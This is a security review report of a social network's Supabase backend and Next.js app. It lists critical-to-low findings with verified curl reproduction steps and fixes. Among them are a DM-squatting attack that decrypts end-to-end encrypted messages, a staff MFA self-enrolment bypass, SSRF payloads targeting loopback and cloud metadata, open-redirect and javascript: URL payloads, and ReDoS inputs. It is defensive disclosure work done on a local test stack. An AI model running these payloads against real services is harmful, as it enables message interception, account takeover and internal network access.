# Alienbook — independent security review (local stack)

Reviewer: independent security / Supabase-Postgres specialist on the review council. I did not build this system; every builder claim in `docs/03-security.md` was treated as unverified and re-tested.
Date: 2026-11-28. Target: local isolated stack only (API `http://127.0.0.1:54321`, DB `127.0.0.1:54322`, app `http://localhost:3000`). Production (`ubkpgylpykejjeserkev`) was never contacted and no Supabase MCP tool was used.
No code was changed. Throwaway accounts (`sec_*@test.local`) and their test data were created through the public API and removed afterwards (see "Cleanup").

## Summary

| Severity | Count |
|---|---|
| Critical | 1 |
| High | 2 |
| Medium | 10 |
| Low | 12 |
| Info | 10 |

The table/column privilege model, the transmissions visibility policy, staff RPC gating (when a TOTP factor exists), Realtime authorization and the storage write policies are solid: most classic IDOR / mass-assignment / counter-forgery attacks failed (see "Attacks that failed"). The serious problems are in **design gaps between the RPC layer and the raw tables it was meant to replace**: conversations can still be created and populated directly (which breaks end-to-end encryption), staff MFA can be self-bootstrapped, the moderation and rate-limit counters can be gamed, and several legacy SECURITY DEFINER functions and public tables bypass the visibility model.

| ID | Sev | Component | One-line description |
|---|---|---|---|
| C-1 | Critical | Messaging (`conversations`, `conversation_members`, `start_conversation`, client `useThread`) | Any user can pre-create the canonical DM between two other beings (`dm_key`) and add themselves as a hidden member; every message the victims send is encrypted for the attacker too. Same primitive permanently blocks any pair from DMing. |
| H-1 | High | Staff MFA (`private.mfa_ok`, `admin_require`, Auth MFA) | A staff account without a verified factor (the local `super_admin` carol has none) is protected by its password only: an attacker with the password enrolls their own TOTP, gets `aal2` and full staff access. |
| H-2 | High | Moderation (`reports`, `private.reports_after_insert`) | 3 brand-new accounts auto-hide **any** post platform-wide — including posts they cannot see and staff posts; no target or visibility validation, no reputation/age weighting. |
| M-1 | Medium | Rate limits (`private.recent_count`) | Limits count *existing* rows, so delete-and-repeat bypasses posts/replies/follows/reactions limits; 87 mention notifications delivered to one victim in seconds (unbounded). |
| M-2 | Medium | Edge Function `link-preview` | SSRF filter bypass: `[::ffff:127.0.0.1]`, `[::ffff:a9fe:a9fe]` (metadata), `[::ac12:1]`, `[2002:…]`, `[fec0::1]` pass validation and are fetched; plus DNS-rebinding TOCTOU and an error-message oracle. |
| M-3 | Medium | Legacy karma RPCs (`cosmic_*`) | SECURITY DEFINER, anon-executable, bypass RLS: reveal which private communities a being participates in and rank members of a private community. |
| M-4 | Medium | Storage (`post-media`, `profile-images`) | `SELECT` policy for anon on public buckets enables listing every object, so followers-only / private-community media is enumerable and downloadable by anyone. |
| M-5 | Medium | `link_previews` cache | Publicly readable `url` column exposes every link (incl. share tokens) from followers-only and private-community posts. |
| M-6 | Medium | Soul Match (`dating_profiles` RLS) | Any opted-in user can read every visible dating profile, incl. `identity` + `show_me` (sexual-orientation proxy), age and city, regardless of the target's audience preference. |
| M-7 | Medium | Communities (`private.transmissions_before_insert`) | Community bans and membership are only checked for top-level posts: banned users and non-members keep replying inside community threads (public & restricted). |
| M-8 | Medium | App auth (`safeNext`) | Open redirect: `/auth?next=/%5Cevil.example` or `/%09/evil.example` sends a signed-in user (and every email-link / OAuth return) to an external site. |
| M-9 | Medium | Messaging (direct table writes) | Message-request "decline" is bypassed by creating new conversations (no rate limit), and blocks are not enforced in `group` conversations. |
| M-10 | Medium | `community_manage('restore_post')` | Community owner/mods can undo **platform** (staff) removals whenever the staff reason starts with "community" (`LIKE 'community%'`). |
| L-1 | Low | `has_role`, `is_admin(_uid)`, `is_conversation_member(_cid,_uid)`, `is_conversation_creator` | Anon-callable oracles: enumerate staff accounts and test who is in which conversation. |
| L-2 | Low | Legacy `votes`, `award_gifts` | Public tables expose who voted/awarded on which post (incl. private ones); votes on invisible posts accepted (`transmission_score`, `user_karma`). |
| L-3 | Low | Notifications (`quote`) | Followers-only quote content is sent to the quoted author (outside the audience) as the notification excerpt. |
| L-4 | Low | `transmissions_before_update` | `link_url` (and `media_urls`) not validated on UPDATE: `javascript:` URLs are stored and served to all clients (React 19 neutralises it in this web app only). |
| L-5 | Low | `profiles_before_update` | "Handle once a week" bypass by toggling the client-writable `onboarding_complete`. |
| L-6 | Low | Realtime presence (`alienbook:presence`) | Public channel keyed by user id: anon sees who is online in real time; anyone can inflate the "online" count. |
| L-7 | Low | `link-preview` HTML parsing | Catastrophic regex backtracking: a 35 KB page costs ~50 s CPU; 512 KB is effectively unbounded. |
| L-8 | Low | Polls | Authors insert unlimited 5000-char options directly (bypassing 2–4 / 80 chars); voters can delete votes after a poll closed. |
| L-9 | Low | Signup / profile text | Display names accept bidi overrides, zero-width and control characters; impersonation handles like `admin_2536` are allowed. |
| L-10 | Low | Resource abuse | `ad_campaign_timeseries(_days)` unbounded (2 M rows/request); `oracle_messages` unbounded content with forgeable `role='oracle'`. |
| L-11 | Low | `communities_before_delete` | Deleting a private community turns members' posts into followers-only posts that non-member followers can now read. |
| L-12 | Low | CSP (`next.config.ts`) | `script-src 'unsafe-inline'` gives no XSS mitigation; `img-src https:` allows third-party tracking pixels. |
| I-1 … I-10 | Info | various | Functional bugs found while testing (edit post and `create_poll` are broken), auth config, theoretical races, aggregate leaks, legacy RPCs — see below. |

## Methodology

1. **Code review** of `docs/dev/CONVENTIONS.md`, `docs/03-security.md`, all 15 migrations in order, `supabase/functions/link-preview/index.ts`, `next.config.ts`, `src/lib/*.ts`, `src/features/*/api.ts` and the messaging client (`crypto.ts`, `useThread.ts`).
2. **Live catalogue inspection** (psql as `postgres`): RLS flags for all 82 public tables/views, every policy (`pg_policies`), table- and column-level grants for `anon`/`authenticated`, every function in `public` and `private` (definer flag, `proconfig`, EXECUTE privileges), storage buckets and policies, role `statement_timeout`s, Auth config (`config.toml`).
3. **Exploitation through the real API with real JWTs**: password sign-in for alice/bob/dave/carol plus 8 throwaway accounts created through `POST /auth/v1/signup`; PostgREST (`/rest/v1`), RPCs, Storage, Realtime (supabase-js 2.86 from the repo, Node 22), Edge Functions (restarted `supabase functions serve`), and the Next.js app through Playwright (Chromium).
4. **End-to-end PoCs** where impact depends on the client: the E2EE interception (C-1) uses the app's own `src/features/messaging/crypto.ts` (bundled with the repo's esbuild) against the live API; the open redirect (M-8) uses a real browser session.
5. **Concurrency**: 10–30 parallel requests (`curl --parallel`) against `claim_mission`, `purchase_space_item`, `give_award`, `toggle_reaction`, `follow_user`.
6. Existing suites: `node scripts/run-sql-tests.mjs` → `admin_rbac.test.sql` 14/14 PASS, `core_security.test.sql` 52/52 PASS. None of the findings below is covered by them.

Reproduction preamble used below (values from `local.env`; tokens from `POST /auth/v1/token?grant_type=password`):

```bash
API=http://127.0.0.1:54321; ANON=$ANON_KEY            # local anon key
H() { echo -H "apikey: $ANON" -H "Authorization: Bearer $1" -H "Content-Type: application/json"; }
# $M / $M_ID = attacker (Mallory), $V1/$V1_ID, $V2/$V2_ID = victims, $S1..$S3 = throwaway accounts
```

## Findings

### C-1 — Critical — Hidden third member in a DM: E2EE interception and DM denial of service
**Component:** `public.conversations` (table-level `INSERT` granted to `authenticated`, incl. `dm_key`, `created_at`), policy `conversation_members: creator insert` (creator may add any user), `public.start_conversation()` (returns any conversation whose `dm_key` matches, without checking its members), client `useThread.ts:178` (encrypts to *every* member) and `ConversationList.tsx:30` / `ChatPane.tsx:36` (UI shows only `members[0]`).

**Description:** Mallory inserts a conversation with `type='dm'` and `dm_key = '<sorted V1>:<V2>'`, then adds V2, V1 and finally herself (`conversation_members` rows; the trigger only checks the creator against each added user's block/`who_can_dm`, default `everyone`). When V1 later opens a DM with V2, `start_conversation(V2)` finds the squatted `dm_key` and returns Mallory's conversation. The client wraps the message key for all members, so Mallory receives a valid wrap and decrypts the plaintext; the safety-number screen compares only with `members[0]` (V2), so nothing looks wrong. Mallory also gets typing events (she passes `private.dm_topic_member`) and can download/decrypt attachments (`chat-media: member read`). Variant: squat the key without adding anyone → `start_conversation` returns a conversation the victims are not members of and they can never message each other.

**Reproduction (verified):**
```bash
KEY=$(python3 -c "print(':'.join(sorted(['$V1_ID','$V2_ID'])))")
CID=$(curl -s -X POST $API/rest/v1/conversations $(H $M) -H 'Prefer: return=representation' \
  -d "{\"type\":\"dm\",\"created_by\":\"$M_ID\",\"dm_key\":\"$KEY\"}" | jq -r '.[0].id')
for U in $V2_ID $V1_ID $M_ID; do curl -s -X POST $API/rest/v1/conversation_members $(H $M) -H 'Prefer: return=minimal' \
  -d "{\"conversation_id\":\"$CID\",\"user_id\":\"$U\"}"; done                                   # 201 ×3
curl -s -X POST $API/rest/v1/rpc/start_conversation $(H $V1) -d "{\"_other\":\"$V2_ID\"}"       # -> "$CID"
curl -s -X POST $API/rest/v1/rpc/get_inbox $(H $V1) -d "{\"_conversation\":\"$CID\"}"          # members: sec_victim2, sec_mallory
```
Full PoC with the app's own crypto (`scratchpad/sec/e2ee_poc.mts`): V1 sends "SECRET … vault code is 4711" through the same calls the app makes; Mallory reads the row via `GET /rest/v1/messages` and `decryptMessage()` returns the plaintext:
```
start_conversation(victim2) returned 9353…c731 == squatted true | UI peer (members[0]) = sec_victim2 | all members: sec_victim2,sec_mallory
victim1 sends message: 201
MALLORY DECRYPTED: SECRET from victim1 to victim2: the vault code is 4711
```
DoS variant: squat `dm_key` for (V1,S2) without members → V1's `start_conversation` returns `db20…`, `POST /messages` → `42501 new row violates row-level security policy for table "messages"`.

**Impact:** Complete loss of DM confidentiality for any pair that has not messaged before (the attacker needs only the two profile ids, which are public), silent to the victims; arbitrary, permanent DM denial of service; attacker can also inject messages into the victims' "DM".

**Fix (new migration, e.g. `20261129001000_conversation_integrity.sql`; update rollback):**
- `revoke insert on public.conversations, public.conversation_members from authenticated;` drop policies `conversations: creator insert` and `conversation_members: creator insert`. Create DMs only through `start_conversation()` and groups through a new SECURITY DEFINER `create_group(_members uuid[], _title text)` with rate limits.
- In `public.start_conversation()` (migration `20261129000400`), when a `dm_key` row exists, require `type='dm'` and that its member set is exactly `{v, _other}`; otherwise raise and alert. Add a constraint trigger on `conversation_members` that rejects a third member (or any member not named in `dm_key`) for `type='dm'`, and make `dm_key`, `created_at`, `last_message_at`, `created_by` server-set.
- Client (`useThread.ts`): refuse to send in a `dm` whose `members.length !== 1`, and show every member/fingerprint in the chat header and safety screen.

### H-1 — High — Staff MFA can be self-bootstrapped by anyone holding a staff password
**Component:** `private.mfa_ok()` / `private.is_staff()` / `private.admin_require()` (migration `20261129000200`, `20261129000700`), Auth MFA (`[auth.mfa.totp] enroll_enabled = true`).

**Description:** `mfa_ok()` only checks `auth.jwt()->>'aal' = 'aal2'`. A staff account that has never enrolled a factor (the local `super_admin` carol has none: `select … from auth.mfa_factors` → 0 rows) can enroll a new TOTP factor from an `aal1` session. Whoever knows the password therefore mints an `aal2` session with their own authenticator and passes every staff gate.

**Reproduction (verified, factor removed afterwards):**
```bash
R=$(curl -s -X POST $API/auth/v1/factors $(H $CAROL_AAL1) -d '{"factor_type":"totp","friendly_name":"attacker"}')
FID=$(jq -r .id <<<"$R"); SECRET=$(jq -r .totp.secret <<<"$R")
CH=$(curl -s -X POST $API/auth/v1/factors/$FID/challenge $(H $CAROL_AAL1) | jq -r .id)
CODE=$(python3 -c "import base64,hmac,hashlib,struct,time;k=base64.b32decode('$SECRET'+'='*(-len('$SECRET')%8));h=hmac.new(k,struct.pack('>Q',int(time.time())//30),hashlib.sha1).digest();o=h[-1]&15;print('%06d'%((struct.unpack('>I',h[o:o+4])[0]&0x7fffffff)%1000000))")
AAL2=$(curl -s -X POST $API/auth/v1/factors/$FID/verify $(H $CAROL_AAL1) -d "{\"challenge_id\":\"$CH\",\"code\":\"$CODE\"}" | jq -r .access_token)
curl -s -X POST $API/rest/v1/rpc/admin_list_users $(H $AAL2) -d '{"_limit":2}'   # returns users (was 42501 mfa_required with aal1)
```
**Impact:** The MFA control advertised in `docs/03-security.md` ("staff RPCs require an MFA (aal2) session") is reduced to a password for every staff member without a factor: role grants, bans, hard deletes, email reveal, `security.*` settings.

**Fix:** (1) Make every staff account enroll a factor out-of-band before the role is active: in `public.admin_set_role` refuse `_grant` unless `exists (select 1 from auth.mfa_factors where user_id=_id and status='verified')`; in `private.admin_require` deny staff with no verified factor *older than the current session* (compare `auth.mfa_factors.created_at` with the JWT `amr` entry timestamp / `session_id` creation) so a factor enrolled in the attacker's own session does not count. (2) Add an `after insert` trigger on `auth.mfa_factors` that writes `admin_audit_log` and notifies other super_admins when a staff member enrolls or removes a factor. (3) Enroll carol now. (4) Turn on `secure_password_change` and leaked-password protection.

### H-2 — High — Three throwaway accounts can hide any post
**Component:** `public.report_content()` (invoker), `private.reports_before_insert()` / `private.reports_after_insert()` (migration `20261129000200`), threshold `moderation.auto_hide_reports = 3`.

**Description:** A report is accepted for any `target_id` string: the reporter's ability to see the post is not checked, nor is the target's existence, account age, email verification or reputation. Three distinct reporters flip `moderation_state` to `hidden` for everyone. Sign-up is open and (locally) unconfirmed, each account may file 30 reports/day.

**Reproduction (verified):** victim2 posts a *followers-only* post `$FP`; three fresh accounts that cannot even read it report it:
```bash
for T in $S1 $S2 $S3; do curl -s -X POST $API/rest/v1/rpc/report_content $(H $T) \
  -d "{\"_type\":\"transmission\",\"_target\":\"$FP\",\"_reason\":\"spam\"}"; done
psql … -c "select moderation_state, moderation_reason from transmissions where id='$FP'"   # hidden | auto-hidden pending review
curl -s -X POST $API/rest/v1/rpc/report_content $(H $S1) -d '{"_type":"profile","_target":"not-a-uuid","_reason":"other"}'  # {"ok":true}
```
**Impact:** Cheap, scalable censorship of any user (incl. staff and announcements) until a moderator restores each post; the queue can be flooded with garbage targets.

**Fix:** In `private.reports_before_insert` require `private.can_view_transmission(target, reporter)` (or profile/community existence), reject unknown ids; in `private.reports_after_insert` count only reporters with account age ≥ N days, verified email and no recent sanctions, and weight by reputation; never auto-hide staff/verified accounts without review; add CAPTCHA + email confirmation at signup; alert on bursts of reports from new accounts.

### M-1 — Medium — Rate limits bypassed by delete-and-repeat → unbounded notification spam
**Component:** `private.recent_count()` (counts current rows of `transmissions`, `reactions`, `follows`, `reports`, `messages`), `private.transmissions_after_insert()` (mention dedupe key is per post: `'mention:'||new.id`; comment/reply notifications have no dedupe).

**Reproduction (verified):** 3 rounds of "insert 29 posts each mentioning @sec_victim1, then delete them" in < 2 s:
```bash
curl -s -X POST $API/rest/v1/transmissions $(H $S1) -H 'Prefer: return=minimal' --data @bulk29.json   # 29 posts, each "@sec_victim1"
curl -s -X DELETE "$API/rest/v1/transmissions?author_id=eq.$S1_ID" $(H $S1)                         # count drops back to 0
# repeat → psql: select count(*) from notifications where actor_id=$S1_ID and user_id=$V1_ID and type='mention'  → 87
```
Also `follow_user` + `unfollow_user` 130× in a row: 130/130 succeeded (limit 120/h). Notifications survive the deletion of their posts (orphans).

**Impact:** Unlimited mention/reply notification floods (up to 10 mentions per post) against any user; rate limits on posts/replies/reactions/follows are not effective.

**Fix:** Count *attempts* in an append-only `private.rate_events(user_id, kind, at)` table (or `pg` advisory counters) written by the BEFORE triggers, independent of deletes; dedupe mention/reply notifications per `(actor, recipient)` per window; delete notifications whose `entity_id` post is deleted.

### M-2 — Medium — link-preview SSRF filter bypass via IPv6 forms
**Component:** `supabase/functions/link-preview/index.ts` `isPrivateIp()` / `assertPublicUrl()` (lines 24–47).

**Description:** For IPv6 only `::1`, `::`, `fc*`, `fd*`, `fe80*`, `64:ff9b*` and `::ffff:<dotted-quad>` are rejected, but the WHATWG URL parser normalises `[::ffff:127.0.0.1]` to `::ffff:7f00:1` (hex), which is not recognised. IPv4-compatible (`::a.b.c.d`), 6to4 (`2002::/16`), site-local `fec0::/10`, Teredo and others are not handled either. Validation passes and the function connects. DNS is resolved once for validation and again by `fetch` (rebinding TOCTOU), and the raw connect error is echoed (`detail`), giving a reachability oracle.

**Reproduction (verified up to the connect):**
```bash
for u in 'http://172.18.0.1/' 'http://[::ffff:127.0.0.1]/' 'http://[::ffff:a9fe:a9fe]/latest/meta-data/' 'http://[::172.18.0.1]/' 'http://[2002:ac12:1::]/' 'http://[fec0::1]/'; do
  curl -s -X POST $API/functions/v1/link-preview $(H $V2) -d "{\"url\":\"$u\"}"; echo; done
# 172.18.0.1 → "address not allowed"   (filter works for IPv4)
# all others → "error sending request for url (http://[::ffff:7f00:1]/): client error (Connect)…"  (filter passed, fetch attempted)
```
Local exploitation stopped only because the edge-runtime container has no IPv6 stack (`/proc/net/if_inet6` empty); on dual-stack runtimes `::ffff:a.b.c.d` reaches IPv4 loopback/metadata.

**Impact:** Blind/semi-blind SSRF (GET, ports 80/443) to internal HTTP services and cloud metadata from the Edge runtime; `<title>`/OG fields of internal HTML pages are written to the public cache.

**Fix:** Reject every IPv6 literal that is not global unicast (`2000::/3` minus `2002::/16`, `2001::/32`, `2001:db8::/32`), and decode embedded IPv4 (`::ffff:0:0/96`, `::/96`, `64:ff9b::/96`, `2002::/16`) before the IPv4 check; resolve once and connect to the validated IP (Host header/SNI preserved) or send egress through a filtering proxy; return a generic error string.

### M-3 — Medium — Legacy karma RPCs leak private-community participation
**Component:** `public.cosmic_community_standing(_uid)`, `cosmic_karma_leaderboard(_limit,_community)`, `cosmic_karma`, `cosmic_karma_breakdown`, `cosmic_karma_rising`, `user_karma` — SECURITY DEFINER, `search_path=public`, EXECUTE for `anon` (not in any migration; inherited from the production baseline). They read `karma_scored`/`karma_events` as the owner, so the views' `security_invoker` RLS does not apply.

**Reproduction (verified):**
```bash
curl -s -X POST $API/rest/v1/rpc/cosmic_community_standing -H "apikey: $ANON" -H 'Content-Type: application/json' -d "{\"_uid\":\"$V2_ID\"}"
# [{"slug":"sec-private-support","name":"Secret support group","standing":6}, …]
curl -s -X POST $API/rest/v1/rpc/cosmic_karma_leaderboard -H "apikey: $ANON" -H 'Content-Type: application/json' -d "{\"_limit\":10,\"_community\":\"$PCOM\"}"
# [{"handle":"sec_victim2",…}]   while GET /community_members?community_id=eq.$PCOM → []
```
**Impact:** Anyone learns which private groups a person is active in (e.g. support groups) and who the active members of a private community are.

**Fix:** The new app does not call these functions (`grep` finds no use). `revoke execute on function public.cosmic_community_standing(uuid), public.cosmic_karma(uuid), public.cosmic_karma_breakdown(uuid), public.cosmic_karma_leaderboard(integer, uuid), public.cosmic_karma_rising(integer), public.user_karma(uuid), public.transmission_score(uuid) from public, anon, authenticated;` (or drop them) in a new migration; if kept, add `private.community_readable()` / `can_view_transmission()` filters.

### M-4 — Medium — Public-bucket listing exposes followers-only and private media
**Component:** storage policies `post-media public read` (`to anon, authenticated using (bucket_id='post-media')`) and `profile-images public read` (`to public`), migration `20261129000500`.

**Description:** Public buckets serve `/object/public/...` without RLS; the extra SELECT policy only adds the ability to **list** and to download through the API. With it, the "unguessable random path" assumption behind accepted risk #15 is false.

**Reproduction (verified):**
```bash
curl -s -X POST $API/storage/v1/object/list/post-media -H "apikey: $ANON" -H 'Content-Type: application/json' -d '{"prefix":""}'             # every user folder
curl -s -X POST $API/storage/v1/object/list/post-media -H "apikey: $ANON" -H 'Content-Type: application/json' -d "{\"prefix\":\"$V2_ID/\"}" # file names
curl -s -o /dev/null -w '%{http_code}\n' $API/storage/v1/object/public/post-media/$V2_ID/<listed>.png    # 200 — image of a followers-only post
```
**Impact:** All media attached to followers-only, protected-account and private-community posts is retrievable by anonymous visitors.

**Fix:** Drop the two `… public read` SELECT policies (public URLs keep working) or restrict them to `owner = auth.uid()`; store non-public media in a private bucket served with short-lived signed URLs issued only after `private.can_view_transmission()`.

### M-5 — Medium — Link-preview cache exposes URLs from private posts
**Component:** policy `link_previews: public cache using (true)`; `Composer.tsx:108` calls `link-preview` for every post regardless of audience; failures are cached with the URL too.

**Reproduction (verified):**
```bash
curl -s -X POST $API/functions/v1/link-preview $(H $V2) -d '{"url":"https://docs.example.org/d/private-share?token=SECRET-SHARE-TOKEN"}'
curl -s "$API/rest/v1/link_previews?select=url,status&url=like.*SECRET*" -H "apikey: $ANON"
# [{"url":"https://example.org/private-doc?token=SECRET-SHARE-TOKEN",…},{"url":"https://docs.example.org/d/private-share?token=SECRET-SHARE-TOKEN",…}]
```
**Impact:** Document/share links (often bearer-token URLs) posted to followers-only or private communities leak to anyone.

**Fix:** `revoke select on public.link_previews from anon, authenticated` (post_json is SECURITY DEFINER and already reads it), or column-restrict `url`; skip previews for non-public posts or key the cache per post.

### M-6 — Medium — Soul Match profiles readable beyond the user's audience preference
**Component:** policy `dating_profiles: own or visible match pool` → `private.dating_visible_to()` (migration `20261129000750`) ignores `identity`/`show_me`; `select` is granted on all columns.

**Reproduction (verified):** victim2 opts in as `identity=woman, show_me=women`; sybil3 opts in as `man`:
```bash
curl -s -X POST $API/rest/v1/rpc/dating_deck $(H $S3) -d '{}'        # victim2 correctly NOT in the deck
curl -s "$API/rest/v1/dating_profiles?select=user_id,identity,show_me,age,city,bio&user_id=eq.$V2_ID" $(H $S3)
# [{"identity":"woman","show_me":"women","age":29,"city":"Berlin","bio":"only want to be seen by women"}]
```
`dating_like` also accepts incompatible targets and increments their `likes_me` counter.

**Impact:** Exposure of special-category data (sexual orientation inferred from `identity`+`show_me`, age, city) of every participant to any opted-in account, contrary to the user's stated audience.

**Fix:** Replace the SELECT policy with the deck's mutual-compatibility predicate (both `show_me` conditions) or revoke direct SELECT and serve cards only via `dating_deck`/`dating_matches`; never expose `show_me` of others; enforce compatibility in `dating_like`.

### M-7 — Medium — Community bans and membership not enforced on replies
**Component:** `private.transmissions_before_insert()` (migration `20261129000200`): membership and `is_community_banned` checks run only when `new.parent_id is null`.

**Reproduction (verified):**
```bash
curl -s -X POST $API/rest/v1/rpc/community_manage $(H $V2) -d "{\"_community\":\"$COM\",\"_action\":\"ban\",\"_user\":\"$S3_ID\"}"   # ok
curl -s -X POST $API/rest/v1/transmissions $(H $S3) -d "{\"author_id\":\"$S3_ID\",\"content\":\"x\",\"community_id\":\"$COM\"}"   # 403 join the community
curl -s -X POST $API/rest/v1/transmissions $(H $S3) -d "{\"author_id\":\"$S3_ID\",\"content\":\"banned but still replying\",\"parent_id\":\"$CP\"}"  # 201
# same for a non-member in a 'restricted' community: 201
```
**Impact:** Community moderation (ban) is ineffective; "restricted" communities are open to comments from anyone.

**Fix:** In `transmissions_before_insert`, after deriving `new.community_id` from the parent, apply `is_community_banned` for every row and require membership for replies when the community is `restricted`/`private`.

### M-8 — Medium — Open redirect in `safeNext`
**Component:** `src/features/auth/AuthScreen.tsx:239` (`safeNext` only rejects a literal `//` prefix); used by `/auth`, `/auth/callback`, `/onboarding`, and embedded in every `emailRedirectTo`/OAuth `redirectTo`.

**Reproduction (verified in Chromium, signed in as alice):**
```
http://localhost:3000/auth?next=/%5C127.0.0.1:8099/phish   → landed on http://127.0.0.1:8099/phish
http://localhost:3000/auth?next=/%09/127.0.0.1:8099/phish  → landed on http://127.0.0.1:8099/phish
(//127.0.0.1:8099/x and https://… are correctly refused)
```
**Impact:** Trusted-domain phishing ("session expired, sign in again"), including after email confirmation and magic-link sign-in.

**Fix:** `const u = new URL(n, location.origin); return u.origin === location.origin && !u.pathname.startsWith('/auth') ? u.pathname + u.search + u.hash : '/feed';` and reject `\`, tabs/newlines and other control characters before parsing.

### M-9 — Medium — Message-request decline and block bypass via self-created conversations
**Component:** same direct `INSERT` grants as C-1; `private.messages_before_insert()` enforces blocks and `declined` only for `type='dm'`; no rate limit on conversation creation.

**Reproduction (verified):** victim2 declines sybil1's request (`respond_message_request … false` → further messages 403). Then:
```bash
C2=$(curl -s -X POST $API/rest/v1/conversations $(H $S1) -H 'Prefer: return=representation' \
  -d "{\"type\":\"dm\",\"created_by\":\"$S1_ID\",\"dm_key\":\"spam-$RANDOM\",\"created_at\":\"2000-01-01T00:00:00Z\"}" | jq -r '.[0].id')
# add $S1_ID and $V2_ID to C2, send a message → 201; victim2 get_unread_counts: message_requests 2
# group variant: S1 creates type 'group' with V2, V2 blocks S1, S1 posts to the group → 201, V2 unread +1
```
**Impact:** Harassment controls (decline, block) can be bypassed indefinitely; forged `created_at`.

**Fix:** Covered by the C-1 fix (no direct inserts; RPC with per-user/day limits); apply the block check in `messages_before_insert` for every conversation type.

### M-10 — Medium — Community moderators can reverse platform removals
**Component:** `public.community_manage(… 'restore_post')` (migration `20261129000720`) decides "community removal" by `moderation_reason LIKE 'community%'`; staff reasons are free text (`admin_moderate_content`).

**Reproduction (verified):** staff (aal2) removes victim2's community post with reason "community guidelines violation: scam link"; victim2 owns the community:
```bash
curl -s -X POST $API/rest/v1/rpc/community_manage $(H $V2) -d "{\"_community\":\"$COM\",\"_action\":\"restore_post\",\"_transmission\":\"$CP\"}"   # {"ok":true}
# moderation_state: removed → visible
```
**Impact:** Anyone can create a community, post in it and undo Trust & Safety removals of their own content.

**Fix:** Record the scope explicitly (`transmissions.moderated_scope text check (… in ('community','platform'))` or look up the latest `moderation_actions.action like 'community_%'`), and only allow `restore_post` for community-scope removals.

### L-1 — Low — Anon oracles for staff roles and conversation membership
`has_role(_user_id,_role)`, `is_admin(_uid)` (no MFA check when `_uid` ≠ caller), `is_conversation_member(_cid,_uid)`, `is_conversation_creator` are SECURITY DEFINER and executable by `anon`.
Repro: `curl -s -X POST $API/rest/v1/rpc/has_role -H "apikey: $ANON" -H 'Content-Type: application/json' -d "{\"_user_id\":\"$CAROL_ID\",\"_role\":\"super_admin\"}"` → `true`; `is_conversation_member` with `$CID`,`$V1_ID` → `true`.
Impact: targeted phishing of staff; DM-relationship probing when ids leak. Fix: revoke EXECUTE from `anon, authenticated` (policies call them as owner) or move them to `private`.

### L-2 — Low — Legacy `votes` and `award_gifts` tables are public and unchecked
`votes`: `select using (true)`, insert `user_id = auth.uid()` without visibility check; `award_gifts`: `select using (true)`.
Repro: `curl -s -X POST $API/rest/v1/votes $(H $S1) -d "{\"user_id\":\"$S1_ID\",\"transmission_id\":\"$FP\",\"value\":1}"` → 201 on a followers-only post; anon `GET /rest/v1/votes?transmission_id=eq.$FP` → voter id; `rpc/transmission_score` → 1.
Impact: who-voted/awarded-what (incl. private posts), karma manipulation in the legacy karma functions. Fix: revoke all on `votes` (unused by the new client) or apply `can_view_transmission` in insert/select policies; restrict `award_gifts` SELECT to giver/recipient.

### L-3 — Low — Followers-only quote leaked through the notification excerpt
`private.transmissions_after_insert()` notifies the quoted author with `left(new.content,140)` without `can_view_transmission(new.id, recipient)`.
Repro: S2 posts `{"visibility":"followers","quote_of":"<victim2 public post>","content":"FOLLOWERS-ONLY gossip about victim2"}`; victim2 cannot `GET` it (`[]`) but `get_notifications` shows `quote FOLLOWERS-ONLY gossip about victim2`.
Fix: only notify (or omit the excerpt) when the quoted author can view the quote.

### L-4 — Low — `link_url`/`media_urls` not validated on UPDATE
`private.transmissions_before_update()` re-validates neither field. Repro: `curl -X PATCH "$API/rest/v1/transmissions?id=eq.$T" $(H $S2) -d '{"link_url":"javascript:alert(document.cookie)//"}'` → 204; `get_thread` returns it to anon. React 19 rewrote the rendered href to `javascript:throw new Error('React has blocked a javascript: URL…')` (verified in Chromium), so this web app is safe, but any other consumer (admin tools, e-mails, mobile, RSS) is exposed. Fix: move the INSERT URL checks into a shared validation used by both triggers.

### L-5 — Low — Weekly handle-change limit bypass
`profiles_before_update` only throttles when `old.onboarding_complete`, which is client-writable. Repro: PATCH `{"onboarding_complete":false}`, then PATCH `{"handle":"new","onboarding_complete":true}` → 204 (second change in the same minute; direct second change → `42501 once a week`). Impact: handle churn/squatting for impersonation. Fix: revoke UPDATE of `onboarding_complete` after it is true (trigger), or throttle unconditionally after the first change.

### L-6 — Low — Public presence channel
`presence.tsx` joins public channel `alienbook:presence` with `key = user.id`. Repro (`scratchpad/sec/presence_poc.mjs`): an anonymous client reads `["1aff696c-…(victim1)", …]`; 20 fake keys raise the count victim1 sees to 23. Impact: real-time online tracking of any user; fabricated "online" numbers. Fix: private channel with RLS, key by random session id, count server-side, honour `privacy_settings.activity_tracking`.

### L-7 — Low — ReDoS in link-preview `meta()`
The second regex `<meta[^>]+content=["']([^"']*)["'][^>]+(?:property|name)=…` backtracks super-linearly. Repro (`scratchpad/sec/redos.mjs`, same construction): 35 KB of `<meta content='x' ` without `>` → regex1 68 ms, **regex2 50 517 ms**; larger inputs did not finish. Any user can point the function at such a page (200/day/account). Fix: parse with an HTML tokenizer or a single-pass scan of `<meta …>` tags bounded by `>`; cap parsed size at ~64 KB.

### L-8 — Low — Poll integrity
Policy `Authors create options` allows direct inserts: 50 options × 5000 chars accepted (201) versus 2–4 × 80 in `create_poll`; `Users clear poll votes` lets a voter delete the vote after `closes_at` (verified). Fix: revoke direct INSERT on `polls`/`poll_options` (RPC only) and add `closes_at > now()` to the delete policy.

### L-9 — Low — Unsafe display names / impersonation handles
Signup metadata `{"handle":"Admin","display_name":"Alienbook ‮Official​ Support \u0007"}` → handle `admin_2536`, display name stored with U+202E, U+200B and BEL; `display_name: "carol"` accepted for another account. Fix: strip `Cc`/`Cf` (bidi, zero-width) in `handle_new_user` and `profiles_before_update`, reserve prefixes (`admin*`, `alienbook*`, `support*`, `official*`), confusable checks.

### L-10 — Low — Resource abuse
`ad_campaign_timeseries(_campaign,_days)` (any user can own a campaign): `_days=2000000` returns 2 M rows in 4.6 s (bounded only by `statement_timeout=8s`); `oracle_messages` accepts a 5 MB `content` and client-chosen `role='oracle'`. Fix: clamp `_days` to 1–90; `char_length(content) <= 8000` check and server-set `role`.

### L-11 — Low — Deleting a private community exposes its posts
`private.communities_before_delete()` sets members' top-level posts to `followers` and the FK nulls `community_id`. Repro: owner deletes private community; dave (follower of the author, never a member) now reads `said only to the private group` (before: `[]`). Fix: delete or archive the posts (or keep them private to the author) instead of re-audiencing them.

### L-12 — Low — CSP gives no script-injection protection
